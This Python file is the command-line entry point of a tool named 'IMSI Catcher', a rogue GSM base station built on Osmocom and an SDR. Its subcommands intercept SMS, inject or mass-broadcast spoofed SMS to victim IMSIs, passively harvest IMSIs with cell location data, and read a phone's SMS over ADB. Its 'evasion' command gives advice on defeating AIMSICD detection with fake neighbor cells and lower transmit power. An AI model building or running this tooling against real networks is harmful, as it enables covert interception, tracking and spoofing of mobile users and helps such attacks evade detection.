#!/usr/bin/env python3
"""
IMSI Catcher - IMSI Catcher

Usage:
    python main.py api          # API REST
    python main.py capture      # Capture SMS
    python main.py inject       # Injection SMS
    python main.py broadcast    # Broadcast SMS
    python main.py scan         # Scanner passif IMSI
    python main.py android      # Bridge Android
    python main.py validate     # Validation BTS
    python main.py evasion      # Analyse détection
    python main.py status       # Statut système
"""

import argparse
import sys
import os

sys.path.insert(0, os.path.join(os.path.dirname(__file__), 'src'))


# ------ Subcommand handlers ------

def cmd_api(args):
    from api.rest_api import app

    ssl_context = None
    if args.ssl:
        if args.cert and args.key:
            ssl_context = (args.cert, args.key)  # Production: use real certs
            print(f"[*] HTTPS enabled with cert: {args.cert}")
        else:
            ssl_context = 'adhoc'  # Dev only - pyopenssl required
            print("[*] HTTPS enabled (self-signed cert)")

    protocol = "https" if args.ssl else "http"
    print(f"[*] Starting REST API on {protocol}://{args.host}:{args.port}")
    print(f"[*] Dashboard: {protocol}://{args.host}:{args.port}/dashboard")
    print(f"[*] Login: {protocol}://{args.host}:{args.port}/login")

    app.run(host=args.host, port=args.port, debug=args.debug, ssl_context=ssl_context)


def cmd_capture(args):
    from core.osmo_hook import start_capture, stop_capture
    from core.sms_interceptor import get_interceptor

    print(f"[*] Starting SMS capture (method: {args.method})")

    interceptor = get_interceptor()

    def print_sms(sms):
        print(f"[SMS] {sms.direction} | {sms.src_imsi} -> {sms.dst_imsi}")
        print(f"      {sms.user_data[:50]}...")

    interceptor.register_callback(print_sms)

    start_capture(method=args.method, log_path=args.log)

    print("[*] Capture active. Ctrl+C to stop.")

    try:
        import time
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n[*] Stopping capture...")
        stop_capture()


def cmd_inject(args):
    from core.sms_injector import get_injector, SMSJob

    job = SMSJob(
        dest_imsi=args.imsi,
        sender_msisdn=args.sender,
        text=args.message
    )

    print(f"[*] Sending SMS to {args.imsi}")

    injector = get_injector(args.host, args.port)
    injector.connect()
    success = injector.send_sms(job)
    injector.disconnect()

    if success:
        print("[+] SMS envoyé")
    else:
        print(f"[-] Failed: {job.error}")


def cmd_broadcast(args):
    from core.sms_injector import get_injector

    if args.file:
        with open(args.file) as f:
            imsi_list = [line.strip() for line in f if line.strip()]
    else:
        imsi_list = args.imsis.split(',')

    print(f"[*] Broadcasting to {len(imsi_list)} targets")

    def progress(current, total, success):
        status = "OK" if success else "FAIL"
        print(f"  [{current}/{total}] {status}")

    injector = get_injector(args.host, args.port)
    result = injector.broadcast(imsi_list, args.sender, args.message, progress)

    print(f"\n[*] Done: {result.sent}/{result.total} sent")


def cmd_scan(args):
    from scanner.gsmtap_parser import GsmtapReceiver
    from scanner.mcc_decoder import MCCDecoder
    import subprocess
    import time

    decoder = MCCDecoder()

    if args.frequencies:
        print("[*] Scanning GSM frequencies (grgsm_scanner)...")
        try:
            result = subprocess.run(['grgsm_scanner', '-v'],
                                    capture_output=True, text=True, timeout=60)
            print(result.stdout)
            if result.stderr:
                print(result.stderr)
        except FileNotFoundError:
            print("[-] grgsm_scanner not found!")
            print("    Installer: sudo apt install gr-gsm")
        except subprocess.TimeoutExpired:
            print("[-] Timeout scan")
        return

    livemon_proc = None
    if args.freq:
        print(f"[*] Starting grgsm_livemon on {args.freq} MHz...")
        try:
            livemon_proc = subprocess.Popen(
                ['grgsm_livemon', '-f', f'{args.freq}M'],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL
            )
            time.sleep(2)
            print(f"[+] grgsm_livemon started (PID: {livemon_proc.pid})")
        except FileNotFoundError:
            print("[!] grgsm_livemon not found, UDP listen only")

    captured = []

    def on_imsi(capture):
        info = decoder.decode_imsi(capture.imsi)
        country = info.country if info else "?"
        operator = info.operator if info else "?"
        print(f"[IMSI] {capture.imsi} | {country} | {operator} | "
              f"LAC:{capture.lac} CID:{capture.cell_id} | {capture.signal_dbm}dBm")
        captured.append(capture)

    def on_cell(cell):
        info = decoder.decode_imsi(f"{cell.mcc}{cell.mnc}0000000000")
        operator = info.operator if info else "?"
        print(f"[CELL] MCC:{cell.mcc} MNC:{cell.mnc} | LAC:{cell.lac} "
              f"CID:{cell.cell_id} | ARFCN:{cell.arfcn} | {operator}")

    # Start receiver
    receiver = GsmtapReceiver(port=args.port)
    receiver.start(on_imsi=on_imsi, on_cell=on_cell)

    print(f"[*] Listening GSMTAP on UDP {args.port}")
    print("[*] Ctrl+C pour arrêter\n")

    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n[*] Stopping...")
        receiver.stop()

        if livemon_proc:
            livemon_proc.terminate()
            print("[*] grgsm_livemon stopped")

        stats = receiver.parser.get_stats()
        print(f"\n[*] Total IMSI: {stats['total_imsi']}")
        print(f"[*] Cellule: MCC:{stats['current_cell']['mcc']} "
              f"MNC:{stats['current_cell']['mnc']}")

        if args.export and captured:
            import json
            with open(args.export, 'w') as f:
                json.dump([{
                    'imsi': c.imsi,
                    'mcc': c.mcc,
                    'mnc': c.mnc,
                    'lac': c.lac,
                    'cell_id': c.cell_id,
                    'signal_dbm': c.signal_dbm,
                    'timestamp': c.timestamp.isoformat()
                } for c in captured], f, indent=2)
            print(f"[*] Exported to {args.export}")


def cmd_android(args):
    from scanner.android_bridge import AndroidBridge

    bridge = AndroidBridge(args.device)

    if not bridge.connect():
        print("[-] Android connection failed")
        print("    Check: USB + USB debugging enabled")
        return

    if args.cell:
        cells = bridge.get_cell_info()
        if cells:
            c = cells[0]
            print(f"Network: {c.mcc}/{c.mnc}")
            print(f"LAC: {c.lac} | CID: {c.cid}")
            print(f"Signal: {c.rssi} dBm")
    elif args.sms:
        for sms in bridge.get_sms_inbox(args.limit):
            print(f"[{sms.address}] {sms.body[:50]}...")
    elif args.monitor:
        print("[*] Monitoring cellules...")
        bridge.monitor_cells()
    else:
        info = bridge.get_device_info()
        print(f"=== {info.get('manufacturer')} {info.get('model')} ===")
        print(f"Android {info.get('android_version')}")

        cells = bridge.get_cell_info()
        if cells:
            print(f"Network: {cells[0].mcc}/{cells[0].mnc}")


def cmd_validate(args):
    from scanner.cell_validator import CellValidator

    validator = CellValidator(args.device)

    if args.config:
        validator.load_bts_config(args.config)
    else:
        validator.our_lac = args.lac
        validator.our_cid = args.cid

    print(f"[*] Validation BTS: LAC={validator.our_lac} CID={validator.our_cid}")

    if args.monitor:
        print("[*] Mode monitoring - Ctrl+C pour arrêter\n")
        validator.monitor_attachments(
            callback=lambda c: print(f"  Cell: LAC={c.lac} CID={c.cid} {c.rssi}dBm"),
            duration=args.timeout
        )
    else:
        result = validator.validate_bts(timeout=args.timeout)

        print("\n=== Validation Result ===")
        status = "✓" if result.success else "✗"
        print(f"Status: {status} {result.message}")
        print(f"Our cell visible: {result.our_cell_visible}")
        print(f"Phone registered: {result.our_cell_registered}")
        print(f"Signal: {result.signal_strength} dBm")
        print(f"Competing cells: {result.competing_cells}")

        if result.strongest_competitor:
            c = result.strongest_competitor
            print(f"Strongest competitor: LAC={c.lac} CID={c.cid} ({c.rssi} dBm)")


def cmd_evasion(args):
    from core.detection_evasion import DetectionAnalyzer, EvasionManager, print_risk_report

    analyzer = DetectionAnalyzer()

    print("[*] AIMSICD detection risk analysis")
    print(f"    Signal: {args.signal} dBm")
    print(f"    Cipher: {args.cipher}")

    config = {
        'tx_power': args.signal,
        'neighbors': [],  # No neighbors by default
        'cipher': args.cipher
    }

    try:
        with open(args.config) as f:
            content = f.read()
            # Count neighbor cells
            import re
            neighbors = re.findall(r'neighbor_list\s+add\s+arfcn\s+(\d+)', content)
            config['neighbors'] = [{'arfcn': int(a)} for a in neighbors]
            print(f"    Neighbors: {len(neighbors)} cells")
    except FileNotFoundError:
        pass  # No config file, use defaults

    risks = analyzer.full_assessment(config)
    print_risk_report(risks)

    evasion = EvasionManager()

    print("\n[*] Anti-detection recommendations:")

    if not config['neighbors']:
        fake_neighbors = evasion.generate_fake_neighbors(our_arfcn=100)
        print(f"  - Add {len(fake_neighbors)} fake neighbors in SI5")
        for n in fake_neighbors[:3]:
            print(f"    neighbor_list add arfcn {n['arfcn']}")

    if args.signal > -60:
        print(f"  - Reduce TX power: {args.signal} -> -65 dBm")

    if args.cipher.upper() in ['NONE', 'A5/0']:
        print("  - ENABLE A5/1 cipher minimum!")


def cmd_status(args):
    import subprocess

    print("=== IMSI Catcher Status ===\n")

    # Processus Osmocom
    print("[Processus Osmocom]")
    for proc in ['osmo-hlr', 'osmo-msc', 'osmo-bsc', 'osmo-trx-lms', 'osmo-bts-trx']:
        result = subprocess.run(['pgrep', '-x', proc], capture_output=True)
        status = "✓ Running" if result.returncode == 0 else "✗ Stopped"
        print(f"  {proc}: {status}")

    # LimeSDR
    print("\n[SDR]")
    try:
        result = subprocess.run(['LimeUtil', '--find'], capture_output=True, text=True)
        if 'LimeSDR' in result.stdout:
            print("  LimeSDR: ✓ Detected")
        else:
            print("  LimeSDR: ✗ Not detected")
    except FileNotFoundError:
        print("  LimeUtil: ✗ Not installed")

    # Stats interception
    print("\n[Interception]")
    try:
        from core.sms_interceptor import get_interceptor
        interceptor = get_interceptor()
        stats = interceptor.get_stats()
        print(f"  SMS intercepted: {stats.get('total_sms', 0)}")
        print(f"  Targets observed: {stats.get('total_targets', 0)}")
    except Exception as e:
        print(f"  Error: {e}")

    # API
    print("\n[API]")
    try:
        import requests
        r = requests.get('http://localhost:5000/api/v1/health', timeout=2)
        if r.status_code == 200:
            print("  API REST: ✓ Running")
        else:
            print("  API REST: ✗ Error")
    except (ConnectionError, OSError):
        print("  API REST: ✗ Not running")


def main():
    parser = argparse.ArgumentParser(
        description="IMSI Catcher - IMSI Catcher",
        formatter_class=argparse.RawDescriptionHelpFormatter
    )

    subparsers = parser.add_subparsers(dest='command', help='Commands')

    # API
    api_parser = subparsers.add_parser('api', help='Start REST API')
    api_parser.add_argument('--host', default='0.0.0.0', help='Listen address')
    api_parser.add_argument('--port', type=int, default=5000, help='Port')
    api_parser.add_argument('--debug', action='store_true', help='Debug mode')
    api_parser.add_argument('--ssl', action='store_true', help='Enable HTTPS')
    api_parser.add_argument('--cert', help='SSL certificate path')
    api_parser.add_argument('--key', help='SSL private key path')

    # Capture
    capture_parser = subparsers.add_parser('capture', help='Capture SMS')
    capture_parser.add_argument('--method', choices=['log', 'vty'], default='log')
    capture_parser.add_argument('--log', default='/var/log/osmocom/osmo-msc.log')

    # Inject
    inject_parser = subparsers.add_parser('inject', help='Injection SMS')
    inject_parser.add_argument('--imsi', required=True, help='Destination IMSI')
    inject_parser.add_argument('--sender', default='ALERT', help='Sender')
    inject_parser.add_argument('--message', required=True, help='Message')
    inject_parser.add_argument('--host', default='127.0.0.1', help='MSC host')
    inject_parser.add_argument('--port', type=int, default=4254, help='MSC port')

    # Broadcast
    bcast_parser = subparsers.add_parser('broadcast', help='Broadcast SMS')
    bcast_parser.add_argument('--imsis', help='IMSI list (comma-separated)')
    bcast_parser.add_argument('--file', help='File with IMSI (one per line)')
    bcast_parser.add_argument('--sender', default='ALERT', help='Sender')
    bcast_parser.add_argument('--message', required=True, help='Message')
    bcast_parser.add_argument('--host', default='127.0.0.1', help='MSC host')
    bcast_parser.add_argument('--port', type=int, default=4254, help='MSC port')

    # Passive scan
    scan_parser = subparsers.add_parser('scan', help='Passive IMSI scanner (RTL-SDR + gr-gsm)')
    scan_parser.add_argument('--freq', type=float, help='Frequency MHz (e.g. 925.4)')
    scan_parser.add_argument('--frequencies', '-f', action='store_true', help='Scan available frequencies')
    scan_parser.add_argument('--port', type=int, default=4729, help='GSMTAP UDP port (default: 4729)')
    scan_parser.add_argument('--export', help='Export IMSI to JSON file')

    # Android bridge
    android_parser = subparsers.add_parser('android', help='Android phone bridge')
    android_parser.add_argument('--device', '-d', help='ADB device ID')
    android_parser.add_argument('--cell', '-c', action='store_true', help='Show cell info')
    android_parser.add_argument('--sms', '-s', action='store_true', help='Read SMS')
    android_parser.add_argument('--monitor', '-m', action='store_true', help='Monitor cells')
    android_parser.add_argument('--limit', type=int, default=20, help='SMS limit')

    # Status
    status_parser = subparsers.add_parser('status', help='System status')

    # Validate BTS (uses Android phone as probe)
    validate_parser = subparsers.add_parser('validate', help='Validate BTS via Android phone')
    validate_parser.add_argument('--device', '-d', help='ADB device ID')
    validate_parser.add_argument('--lac', type=int, default=1, help='Expected LAC')
    validate_parser.add_argument('--cid', type=int, default=1, help='Expected Cell ID')
    validate_parser.add_argument('--timeout', '-t', type=int, default=30, help='Timeout (sec)')
    validate_parser.add_argument('--monitor', '-m', action='store_true', help='Continuous monitoring mode')
    validate_parser.add_argument('--config', help='Load config from osmo-bsc.cfg')

    # Evasion analysis
    evasion_parser = subparsers.add_parser('evasion', help='AIMSICD detection risk analysis')
    evasion_parser.add_argument('--config', default='config/osmocom/osmo-bsc.cfg', help='BSC config')
    evasion_parser.add_argument('--signal', type=int, default=-65, help='TX power (dBm)')
    evasion_parser.add_argument('--cipher', default='A5/1', help='Cipher mode')

    args = parser.parse_args()

    if args.command == 'api':
        cmd_api(args)
    elif args.command == 'capture':
        cmd_capture(args)
    elif args.command == 'inject':
        cmd_inject(args)
    elif args.command == 'broadcast':
        cmd_broadcast(args)
    elif args.command == 'scan':
        cmd_scan(args)
    elif args.command == 'android':
        cmd_android(args)
    elif args.command == 'status':
        cmd_status(args)
    elif args.command == 'validate':
        cmd_validate(args)
    elif args.command == 'evasion':
        cmd_evasion(args)
    else:
        parser.print_help()


if __name__ == '__main__':
    main()
